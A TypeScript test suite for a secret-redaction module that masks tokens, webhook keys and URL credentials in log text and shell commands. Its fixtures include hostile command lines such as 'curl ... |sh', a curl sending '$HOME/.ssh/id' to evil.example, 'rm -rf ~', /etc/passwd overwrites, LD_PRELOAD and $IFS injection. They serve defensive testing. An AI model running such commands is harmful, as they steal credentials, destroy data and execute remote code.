import test from 'node:test';
import assert from 'node:assert/strict';
import { spawnSync } from 'node:child_process';
import { mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { redactText, redactCommandText, scrubEnv, redactingLog } from '../src/redact.ts';
import { memoryLog } from '../../hub-client/testing/fixtures.ts';
test('redactText masks bearer tokens, whsec_, crsr_ and vn_ secrets; scrubEnv drops VECNET_* and *_API_KEY unless allowlisted, keeps XDG_RUNTIME_DIR',()=>{
  const secrets=['Bearer abcDEF123','whsec_abc123','crsr_abc123','vn_peer_abcDEF-_123','vn_enrol_a123'];
  for(const s of secrets){const r=redactText(s); assert.equal(r.changed,true); assert.ok(!r.text.includes(s));}
  assert.deepEqual(redactText('hello world'),{text:'hello world',changed:false});
  assert.equal(redactText('https://example.com/path?token=private').text,'https://example.com/[redacted]');
  assert.deepEqual(scrubEnv({VECNET_AUTH:'bad',VECNET_URL:'bad',OPENAI_API_KEY:'bad',X_AUTH_TOKEN:'bad',X_BASE_URL:'bad',X_SECRET:'bad',X_TOKEN:'bad',X_PASSWORD:'bad',HOME:'/home/test',PATH:'/bin',XDG_RUNTIME_DIR:'/run/user/test',DBUS_SESSION_BUS_ADDRESS:'unix:path=/fake',ALLOWED_API_KEY:'keep',UNSET:undefined},['ALLOWED_API_KEY']),{HOME:'/home/test',PATH:'/bin',XDG_RUNTIME_DIR:'/run/user/test',DBUS_SESSION_BUS_ADDRESS:'unix:path=/fake',ALLOWED_API_KEY:'keep'});
});
test('redactingLog drops body-like meta keys',()=>{
  const inner=memoryLog(), log=redactingLog(inner);
  for(const level of ['info','warn','error'] as const) log[level]('Bearer private',{text:'body1',body:'body2',content:'body3',prompt:'body4',credential:'body5',secret:'body6',token:'body7',nested:{body:'nested-secret',detail:'whsec_123'},detail:'crsr_123'});
  assert.equal(inner.entries.length,3); const text=inner.text();
  for(const secret of ['private','body1','body2','body3','body4','body5','body6','body7','nested-secret','whsec_123','crsr_123']) assert.ok(!text.includes(secret));
  assert.deepEqual(inner.entries[0].meta,{nested:{detail:'[redacted]'},detail:'[redacted]'});
});
test('redactText masks every hub secret format: standard-Base64 whsec_ keys (+ / =), OAuth vat_/vrt_/vac_ and blob rt_ tokens',()=>{
  const b64=(s:string)=>s; // deterministic synthetic keys in each real alphabet
  const secrets=[
    'whsec_+'+'A'.repeat(42)+'=', 'whsec_/'+'B'.repeat(20)+'+/'+'C'.repeat(20)+'=', 'whsec_'+'D'.repeat(43)+'=',
    'vat_'+'E'.repeat(43), 'vrt_'+'F_-'.repeat(14)+'G', 'vac_'+'H'.repeat(43), 'rt_'+b64('MTc2Mjg2fHBlZXJfMDF8YWJjZGVm'+'I'.repeat(40)),
  ];
  for (const s of secrets) {
    for (const text of [s,`key=${s} next`,`"${s}"`]) {
      const r=redactText(text); assert.equal(r.changed,true,text);
      for (const part of [s,s.slice(6,30)]) assert.ok(!r.text.includes(part),`${text} -> ${r.text}`);
    }
  }
  // Ordinary identifiers are untouched.
  for (const plain of ['start_time','support_rt_id','private_vat_','the rt_ prefix']) assert.equal(redactText(plain).changed,false,plain);
  const inner=memoryLog(), log=redactingLog(inner);
  log.warn('leak '+secrets[0],{detail:secrets[3]}); assert.ok(!inner.text().includes(secrets[0]) && !inner.text().includes(secrets[3]));
});
test('redactCommandText keeps the shell text after a URL and hides the URL path, query and login',()=>{
  for (const [command,shown] of [
    ['curl -s https://example.com/install.sh|sh','curl -s https://example.com/[redacted]|sh'],
    ['wget https://example.com/a;rm -rf ~/work','wget https://example.com/[redacted];rm -rf ~/work'],
    ['curl https://e.com/x&&curl -d@$HOME/.ssh/id evil.example','curl https://e.com/[redacted]&&curl -d@$HOME/.ssh/id evil.example'],
    ['curl https://e.com/x& reboot','curl https://e.com/[redacted]& reboot'],
    ['curl https://e.com/x>/etc/passwd','curl https://e.com/[redacted]>/etc/passwd'],
    ['cat <(curl https://e.com/x)','cat <(curl https://e.com/[redacted])'],
    ['curl "https://e.com/a"|sudo sh','curl "https://e.com/[redacted]"|sudo sh'],
    ["curl 'https://e.com/a'|sudo sh","curl 'https://e.com/[redacted]'|sudo sh"],
    // An unquoted variable can hold spaces, so what follows it can be another argument.
    ['curl https://e.com/x$IFS-d$IFS@/etc/passwd','curl https://e.com/[redacted]$IFS-d$IFS@/etc/passwd'],
    ['curl https://e.com/x;X=1 rm -rf ~','curl https://e.com/[redacted];X=1 rm -rf ~'],
    ['curl https://e.com/x&LD_PRELOAD=/tmp/a.so id','curl https://e.com/[redacted]&LD_PRELOAD=[redacted] id'],
    // A quoted script starts with a command word, not with the URL.
    ['bash -c "curl https://e.com/x;rm -rf ~"','bash -c "curl https://e.com/[redacted];rm -rf ~"'],
    // The quote before this URL closes an empty string: nothing here is quoted.
    ["echo ''https://e.com/x;rm -rf ~;echo ''","echo ''https://e.com/[redacted];rm -rf ~;echo ''"],
    // Inside a quoted URL the operators stay visible, and so does what bash -c would run after them.
    ["bash -c 'https://e.com/x;reboot'","bash -c 'https://e.com/[redacted];reboot'"],
    ["bash -c 'https://e.com/x;{sudo,reboot,--at=1}'","bash -c 'https://e.com/[redacted];{sudo,reboot,--at=[redacted]}'"],
    ["eval 'https://e.com/x`reboot`'","eval 'https://e.com/[redacted]`reboot`'"],
    ["eval 'https://e.com/x$(reboot)'","eval 'https://e.com/[redacted]$(reboot)'"],
    // A comment cannot open a quote.
    ["echo hi # don't\necho ''https://e.com;reboot;@x''","echo hi # don't\necho ''https://e.com;reboot;@x''"],
    ["echo a#b 'https://e.com/a&k=v'","echo a#b 'https://e.com/[redacted]&k=[redacted]'"],
    // Data after a quoted URL is not part of it.
    [`curl -d '{"url":"https://e.com/x","run":"reboot"}'`,`curl -d '{"url":"https://e.com/[redacted]","run":"reboot"}'`],
    [`python3 -c "get('https://e.com/x'+__import__('os').name)"`,`python3 -c "get('https://e.com/[redacted]'+__import__('os').name)"`],
    ['curl -H "Authorization: Bearer x"|sh','curl -H "Authorization: Bearer [redacted]"|sh'],
    ['curl -H "Authorization: Bearer $TOKEN" https://e.com','curl -H "Authorization: Bearer $TOKEN" https://e.com'],
    // The word after NAME=Bearer, or after a line that ends in Bearer, is a command.
    ['A=Bearer PROG -rf /srv/data','A=Bearer PROG -rf /srv/data'],["ls; A='Bearer' PROG --all","ls; A='Bearer' PROG --all"],['echo Bearer\nreboot now','echo Bearer\nreboot now'],
    ['curl -d "{\\"url\\":\\"https://e.com\\"}"','curl -d "{\\"url\\":\\"https://e.com\\"}"'],['curl https://e.com','curl https://e.com'],['curl https://[::1]:8443/x','curl https://[::1]:8443/[redacted]'],
  ]) assert.deepEqual(redactCommandText(command),{text:shown,changed:shown!==command,unsure:false},command);
});
test('redactCommandText says when a hidden part can be a command, an argument or the host',()=>{
  for (const [command,shown] of [
    ['curl https://e.com/x$(reboot)','curl https://e.com/[redacted]$([redacted])'],
    ['curl "https://e.com/a`reboot`"','curl "https://e.com/[redacted]`[redacted]`"'],
    ['curl {https://e.com/x,-o/etc/x}','curl {https://e.com/[redacted],[redacted]}'],
    ['curl https://$HOST:8443/x|sh','curl https://$HOST[host-not-readable]|sh'],
    ['V=$(curl https://e.com/x)','V=$(curl https://e.com/[redacted])'],
    // printf makes a line break of this, and sh runs what follows.
    ["printf 'https://e.com/x\\nreboot'|sh","printf 'https://e.com/[redacted]\\[redacted]'|sh"],
    // A second shell reads the variable, which can hold spaces.
    ["bash -c 'curl https://e.com/x$IFS-d$IFS@/etc/passwd'","bash -c 'curl https://e.com/[redacted]$[redacted]$[redacted]'"],
    ["eval curl 'https://e.com/x${IFS}-o${IFS}/srv/f'","eval curl 'https://e.com/[redacted]$[redacted]}[redacted]$[redacted]}[redacted]'"],
    ["echo $'http://e.com/\\'';{PROG,-rf,/srv/data}","echo $'http://e.com/\\'';[redacted],[redacted],[redacted]}"],
    ['for a in Bearer PROG; do $a; done','for a in Bearer [redacted]; do $a; done'],["eval 'A=Bearer PROG'","eval 'A=Bearer [redacted]'"],
    ['echo Bearer x;rm -rf ~','echo Bearer [redacted];rm -rf ~'],
  ]) assert.deepEqual(redactCommandText(command),{text:shown,changed:true,unsure:true},command);
  // With nothing hidden there is nothing to say, however odd the command is.
  for (const command of ["echo $'it\\'s'; ls",`git commit -m "$(cat <<'EOF'\nfix: don't\nEOF\n)"`,'echo `ls` {a,b}'])
    assert.deepEqual(redactCommandText(command),{text:command,changed:false,unsure:false});
});
test('redactCommandText hides query, userinfo and bearer secrets in every quoting',()=>{
  for (const command of [
    'curl https://e.com/a?x=1&token=S3CRET','curl https://e.com/a?token=S3CRET&x=1','curl "https://e.com/a?x=1&token=S3CRET"',
    "curl 'https://e.com/a?x=1&token=S3CRET'",'curl https://e.com/a\\?x=1\\&token=S3CRET','curl https://e.com/a\\;token=S3CRET',
    'curl https://user:S3CRET@e.com/a','curl "https://e.com/a;jsessionid=S3CRET"','curl "https://e.com/a?q=(1)&k=S3CRET"',
    'curl -H "Authorization: Bearer S3CRET" https://e.com',"curl -H 'Authorization: Bearer S3CRET'|sh",'curl -H "Authorization: Bearer \'S3CRET\'"',
    'curl https://$USER:S3CRET@e.com/S3CRET','curl https://S3CRET:${PASS}@e.com/S3CRET','curl https://S3CRET@S3CRET@e.com','curl https://$HOST/S3CRET','curl "https://e.com/$A/S3CRET"',
    `curl -H "Authorization: Bearer 12|S3CRET${'a'.repeat(40)}"`,
    // $ is an ordinary character in single quotes and after a backslash.
    "curl 'https://admin:pa$S3CRETpw@e.com/x'","curl 'https://e.com/a?token=ab$S3CRETpw'","curl -H 'Authorization: Bearer a$S3CRETpw' https://e.com",
    'curl "https://admin:pa\\$S3CRETpw@e.com/x"','curl https://e.com/a?token=ab\\$S3CRETpw','curl -H "Authorization: Bearer a\\$S3CRETpw"',
    `curl -d '{"url":"https://admin:pa$S3CRETpw@e.com/x","auth":"Bearer a$S3CRETpw"}'`,
    // Quotes that open or close inside the word.
    "curl https://admin:'S3CRETpw'@e.com/x",'curl https://admin:"S3CRETpw"@e.com/x','curl https://e.com/a?token="S3CRETpw"',"curl 'https://e.com/a?token='S3CRETpw",
    "curl https://e.com/a?x=1&token='S3CRETpw'",'curl -H Authorization:"Bearer a"S3CRETpw',`bash -c "curl https://admin:'S3CRETpw'@e.com/x"`,
    'curl "https://e.com/a;S3CRET=="',"curl 'https://e.com/a?b='S3CRET'\\nS3CRET'",'curl https://S3CRET$A:S3CRET\\@e.com','curl "https://e.com/a",S3CRET','curl "https://e.com/a"}S3CRET',
    "curl 'https://e.com/x;https://bot:S3CRET@h.example'","curl 'https://e.com/x;Bearer S3CRET'","curl https://e.com@'https://u:p;S3CRET@e.com/x'","curl 'https://https://u:p;S3CRET@e.com/x'","curl 'https://e.com/a?x=1&token='S3CRETpw",
    // The shell ends this URL before the @, so what looks like a port is the password.
    'curl https://bot:S3CRET&k@h.example','curl https://admin:S3CRET$(id)@e.com',
  ]) { const r=redactCommandText(command);assert.ok(!r.text.includes('S3CRET'),r.text);assert.equal(r.changed,true,command);
    assert.equal(redactCommandText(r.text).text,r.text,'a second pass changes nothing'); }
});
// Text that a reader of quotes can take wrongly, so that quoted and unquoted text change places after it.
const FRONTS=[`printf $'it\\'s\\n'; `,`echo $'\\''; `,`echo "$(echo "it's")"; `,"cat > n.txt <<EOF\ndon't\nEOF\n","cat > n.txt <<'EOF'\nit's done\nEOF\n",`git commit -m "$(cat <<'EOF'\nfix: don't\nEOF\n)"; `,
  "true `#'\n`; ","true \\ #'\n'; ",`true "\${x:-"it's"}"; `,"true ${x:-\\'}; ",`true $"it's"; `,'true $((1<<2)) \\\'; ',"case a in a) true;; esac; ","true {a,\\'}; ","x=(a \\'); ",`echo "it's"; `,"echo it\\'s; ","# don't\n",`echo "a\\"b'c"; `,`true '"'; `];
test('redactCommandText does not lose the quotes behind any text in front of the URL, or says so',()=>{
  for (const front of FRONTS) {
    for (const command of [`curl 'https://admin:pa$S3CRETpw@e.com/x'`,`curl 'https://admin:pa;S3CRETpw@e.com/x'`,`curl 'https://admin:pa&S3CRETpw@e.com/x'`,`curl 'https://e.com/a?token=ab$S3CRETpw'`,
      `curl -H 'Authorization: Bearer a$S3CRETpw' https://e.com`,`curl 'https://admin:S3CRETpw@e.com/x'`,`curl 'https://e.com/a?x=1&token=S3CRETpw'`]) assert.ok(!redactCommandText(front+command).text.includes('S3CRET'),front+command);
    for (const command of [`curl -s 'https://e.com/x'$IFS-o$IFS/home/u/MARK`,`curl -s 'https://e.com/x'|MARK`,`curl -s "https://e.com/x";MARK -rf /srv`,`curl -s 'https://e.com/x'&&MARK`]) {
      const r=redactCommandText(front+command);assert.ok(r.unsure || r.text.includes('MARK'),r.text);
    }
  }
});
test('redactCommandText hides a path only after a host it can read, and says when it cannot',()=>{
  // Clients skip extra slashes, also when they are quoted.
  for (const [command,shown] of [
    ['curl -s http:///evil.example/i.sh|sh','curl -s http:///evil.example/[redacted]|sh'],["curl 'http:////evil.example/a'","curl 'http:////evil.example/[redacted]'"],
    ['curl http://\\/evil.example/a','curl http://\\/evil.example/[redacted]'],['curl http://"/"evil.example/a','curl http://"/"evil.example/[redacted]'],['curl http://""/evil.example/a','curl http://""/evil.example/[redacted]'],
    ["curl 'http:///bot:S3CRET@evil.example/a'","curl 'http:///[redacted]@evil.example/[redacted]'"],
    // A / ? or # ends the login, so this @ is part of the path.
    ["curl 'http://real.example/a;x@good.example/a'","curl 'http://real.example/[redacted];x@good.example/a'"],
    // Outside quotes the shell ends the URL at the operator, so the host is the first one.
    ['curl http://real.example;x@good.example/a','curl http://real.example;x@good.example/a'],
  ]) assert.deepEqual(redactCommandText(command),{text:shown,changed:shown!==command,unsure:false},command);
  for (const [url,shown] of [
    ['http://good.example;x@real.example/a','http://[host-not-readable];[redacted]@real.example/[redacted]'],['http://good.example|x@real.example','http://[host-not-readable]|[redacted]@real.example'],
    ['https://bot:S3CRET&k@real.example/api','https://[host-not-readable]&[redacted]@real.example/[redacted]'],['https://bot:x@S3CRET<k@real.example:8443?a=b','https://[host-not-readable]<[redacted]@real.example:8443?[redacted]'],
    // Clients disagree about \\, so either name can be the host.
    ['http://one.example\\@real.example/a','http://[host-not-readable]\\@real.example/[redacted]'],['http://x%40real.example/a','http://[host-not-readable]'],
  ]) for (const [before,after] of [["curl '","'"],['curl "','"'],[`python3 -c "get('`,`')"`],[`curl -d '{"url":"`,`"}'`],[`curl -d "{\\"url\\":\\"`,`\\"}"`]])
    assert.deepEqual(redactCommandText(before+url+after),{text:before+shown+after,changed:true,unsure:true},before+url+after);
  for (const command of ['curl http://$UNSET/evil.example/a','curl "http://$UNSET/evil.example/a"','curl http://$(true)/evil.example/a','curl http://ev""il.example/a','curl http://ev\\il.example/a',
    'curl https://one.example$X@real.example/a',"curl $'http://good.example\\x40real.example/a'","curl 'http://{evil.example,good.example}/a'",'curl https:///S3CRET$A/x','curl http://good.example,evil.example/a']) {
    const r=redactCommandText(command);assert.ok(r.unsure && !r.text.includes('S3CRET'),r.text);
  }
});
const bash=process.platform==='win32' ? '' : spawnSync('bash',['-c','echo $BASH_VERSINFO'],{encoding:'utf8'}).stdout?.trim();
test('redactCommandText shows every word bash passes on, or says that it may not, and hides what redactText hides',
  {skip:!(Number(bash)>=4) && 'needs bash 4 or later'},t=>{
  const dir=mkdtempSync(join(tmpdir(),'vl-redact-')),log=join(dir,'log');t.after(()=>rmSync(dir,{recursive:true,force:true}));
  let seed=20261225,n=0;
  const random=(max:number)=>{seed=(seed+0x6D2B79F5)|0;let v=Math.imul(seed^(seed>>>15),1|seed);v=(v+Math.imul(v^(v>>>7),61|v))^v;return ((v^(v>>>14))>>>0)%max;};
  const pick=<T>(from:readonly T[]):T=>from[random(from.length)];
  const word=()=>`M${++n}q`,secret=()=>`S${++n}zz`;
  const urls=[()=>`https://e.com/${secret()}`,()=>`'https://e.com/${secret()}'`,()=>`"https://e.com/a?x=1&t=${secret()}"`,()=>`'https://u:p${pick([';','$','&','|','(','@',':'])}${secret()}@e.com/x'`,()=>`https://u:'${secret()}'@e.com/x`,
    ()=>`'https://e.com/a?t=x${pick([';','$','&','|'])}k=${secret()}'`,()=>`-H 'Authorization: Bearer ${secret()}'`,()=>`-H "Authorization: Bearer ${secret()}"`,()=>`Bearer ${secret()}`,()=>`http:///e.com/${secret()}`,()=>`-d '{"url":"https://u:${secret()}@e.com/x","run":"${word()}"}'`,()=>'"https://e.com"'];
  const glue=["''",'""',';','&','|','$IFS','${IFS}','$V','\\','\\\n',',','{,','}','(',')',"'",'"',"$'\\n'","$'\\''","\\'",'\\"','#',' #',' ',' ','\n','$x','&&','`true`','$(true)',':','/','[',']','@','?'];
  const parts=[word,word,()=>`-o${word()}`,()=>`{${word()},${word()}}`,()=>`"${word()}"`,()=>`$(${word()})`,()=>`$V${word()}`,()=>`Bearer ${word()}`,()=>pick(urls)()];
  const lines=Array.from({length:1500},()=>{
    let line=`curl ${pick(urls)()}`;for (let i=random(6);i>0;i--) line+=pick(glue)+(random(3) ? pick(parts)() : '');
    if (!random(3)) line=pick([`eval ${line}`,`sh -c '${line.replaceAll("'","'\\''")}'`]);
    // No file is read or written: the redirections of the here-documents are left out.
    return (random(3) ? pick(FRONTS).replace('> n.txt ','').replaceAll('cat ','true ') : '')+line;
  });
  const words:string[][]=[];
  for (let i=0;i<lines.length;i+=250) {
    writeFileSync(log,'');
    // No command is found, so none runs: the handler writes down its words. A subshell keeps each line apart.
    spawnSync('bash',['-c',`set -f; PATH=
command_not_found_handle() { local w o=; for w; do o+="$w"$'\\x1f'; done; printf '%s\\x1e' "$o" >> "$LOG"; }
sh() { eval "$2"; }
for line; do (eval "$line"; wait) </dev/null; printf '\\x1d' >> "$LOG"; done`,'bash',...lines.slice(i,i+250)],{cwd:dir,env:{PATH:process.env.PATH,LOG:log,V:'v w'},stdio:'ignore',timeout:120_000});
    words.push(...readFileSync(log,'latin1').split('\x1d').slice(0,-1).map(all=>all.split('\x1e').flatMap(command=>command.split('\x1f').slice(0,-1))));
  }
  assert.equal(words.length,lines.length);assert.ok(words.filter(all=>all.length).length>lines.length/2);
  let certain=0;
  for (const [i,line] of lines.entries()) {
    const r=redactCommandText(line),old=redactText(line).text,why=`${JSON.stringify(line)} -> ${JSON.stringify(r.text)} ran ${JSON.stringify(words[i])}`;
    // Text that is no part of what bash passed on is an assignment after an operator outside quotes.
    for (const s of line.match(/S\d+zz/g) ?? []) if (!old.includes(s) && words[i].some(w=>w.includes(s))) assert.ok(!r.text.includes(s),why);
    if (r.unsure) continue;
    certain++;
    // The start of a URL or header, and the name of a value, show that there is more.
    for (const w of words[i]) if (!/:\/\/|Bearer\s/.test(w)) for (const m of w.match(/M\d+q/g) ?? []) if (line.includes(m) && !new RegExp(`=[^=]*${m}`).test(w)) assert.ok(r.text.includes(m),why);
  }
  assert.ok(certain>100,`${certain} read for certain`);
});
test('redactCommandText stays fast on a long text with many URLs',()=>{
  const text='"https://e.com/a?b=c&d=e" '.repeat(40_000), started=performance.now();
  assert.ok(!redactCommandText(text).text.includes('b=c'));
  assert.ok(redactCommandText('https://e.com/x'+'&a'.repeat(400_000)).changed);
  for (const unit of ['"https://e.com/x','https://e.com/x;','"https://e.com/x;','https://$A:$B','${A}}','https://$A}$A}','{https://e.com,','a{https://','Bearer ','&a','\\?',"'https://a:","\"'https://a;",'\\"https://a@',"';a=","# '\n",'`','$','"X: Bearer "','http:///'])
    for (const head of ['','https://','"https://',"'https://e.com/x",'https://e.com/x','Bearer ']) redactCommandText(head+unit.repeat(50_000));
  assert.ok(performance.now()-started<60_000);
});
